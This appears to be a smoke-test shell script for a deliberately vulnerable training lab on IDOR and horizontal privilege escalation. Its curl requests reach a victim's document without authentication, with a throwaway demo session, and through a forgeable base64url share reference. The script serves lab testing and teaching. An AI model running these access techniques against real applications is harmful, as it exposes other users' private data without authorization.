# Smoke test for lab 10 — IDOR / Horizontal Privilege Escalation. Sourced by labs/smoke-test.sh.
#
# The exploit is broken object-level authorization: reach another user's document. The
# flag lives in the executive's document id 1007 (owner a.moreau); the learner only holds
# the throwaway `demo` / `demo123` account. Each tier is solved by a progressively subtler
# technique; low/medium/high must capture the flag, impossible must capture nothing.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low no-auth request must 401.
#   high:   the medium authenticated direct /:id must 403 (ownership now checked).
SMOKE_NEG="medium high"

VICTIM_ID=1007
JAR="/tmp/zaplab10_jar_$$"

# The share ref is base64url of the numeric id — trivially forgeable (that's the point).
ref_of() { node -e 'process.stdout.write(Buffer.from(String(process.argv[1])).toString("base64url"))' "$1"; }
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

# Log in as the throwaway demo account; store the session cookie in $JAR.
_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

smoke_solve() { # base_url level
  local B="$1" level="$2" ref
  case "$level" in
    low)
      # No authentication at all — just enumerate straight to the exec's document.
      curl -s "$B/api/documents/$VICTIM_ID" | _flag ;;
    medium)
      # Must be logged in, but there's no ownership check — the demo account suffices.
      _login_demo "$B"
      curl -s -b "$JAR" "$B/api/documents/$VICTIM_ID" | _flag ;;
    high|impossible)
      # /:id is ownership-checked now → use the forgotten, forgeable share-ref path.
      _login_demo "$B"
      ref="$(ref_of "$VICTIM_ID")"
      curl -s -b "$JAR" "$B/api/documents/ref/$ref" | _flag ;;
  esac
}

smoke_block() { # base_url level  — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  case "$level" in
    medium)
      # low technique: no session → 401, no flag.
      curl -s "$B/api/documents/$VICTIM_ID" | _flag ;;
    high)
      # medium technique: authenticated but direct /:id → ownership check → 403, no flag.
      _login_demo "$B"
      curl -s -b "$JAR" "$B/api/documents/$VICTIM_ID" | _flag ;;
  esac
}
